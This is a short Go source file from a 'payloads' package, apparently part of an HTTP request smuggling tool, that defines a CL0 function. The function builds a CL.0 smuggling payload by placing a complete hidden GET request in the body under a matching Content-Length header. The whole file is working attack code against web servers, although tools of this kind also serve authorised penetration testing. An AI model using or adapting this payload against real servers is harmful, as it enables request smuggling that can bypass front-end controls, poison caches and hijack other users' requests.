package payloads

import (
	"fmt"

	"github.com/R0X4R/smuggler/pkg"
)

// CL0 smuggles a complete request as the body under a matching Content-Length.
func CL0(t *pkg.Target, headers []string, missing string) []byte {
	body := fmt.Sprintf("GET %s HTTP/1.1\r\nHost: %s\r\nX-Ignore: x\r\n\r\n", missing, t.HostHeader)
	framing := fmt.Sprintf("Content-Length: %d\r\n", len(body))
	return []byte(head(t, headers, framing) + body)
}
